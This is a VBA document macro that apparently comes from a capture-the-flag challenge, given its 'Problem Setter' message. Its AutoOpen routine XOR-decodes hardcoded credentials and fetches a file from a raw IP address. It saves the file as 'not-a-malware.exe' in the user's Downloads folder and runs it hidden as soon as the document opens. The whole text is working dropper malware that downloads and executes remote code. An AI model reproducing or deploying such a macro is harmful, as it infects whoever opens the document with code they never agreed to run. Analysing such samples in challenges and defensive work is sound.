Function Decrypt(enc, key) As String
    Dim dec As String
    Dim i As Integer

    For i = LBound(enc) To UBound(enc)
        dec = dec & Chr(enc(i) Xor key)
    Next i

    Decrypt = dec
End Function

Function GetUsername() As String
    Dim EncUser As Variant
    EncUser = Array(107, 126, 111, 114, 105)

    GetUsername = Decrypt(EncUser, 27)
End Function

Function GetPassword() As String
    Dim EncPass As Variant
    EncPass = Array(44, 61, 124, 58, 37, 124, 38, 60, 41, 42)

    GetPassword = Decrypt(EncPass, 72)
End Function

Sub AutoOpen()
    Dim fso As Object
    Set fso = CreateObject("Scripting.FileSystemObject")
    Dim opath As String
    opath = Environ("USERPROFILE") & "\Downloads"

    Dim http As Object
    Set http = CreateObject("WinHttp.WinHttpRequest.5.1")
    Dim bStrm As Object
    Set bStrm = CreateObject("ADODB.Stream")

    Dim url As String
    url = "http://31.97.187.222:6969/download?user=" & GetUsername() & "&pass=" & GetPassword()

    http.Open "GET", url, False
    http.Send

    If http.Status = 200 Then
        With bStrm
            .Type = 1
            .Open
            .Write http.responseBody
            .SaveToFile opath & "\not-a-malware.exe", 2
        End With
    Else
        MsgBox "Please Contact Problem Setter: " & http.Status
    End If
    CreateObject("WScript.Shell").Run opath & "\not-a-malware.exe", 0
End Sub

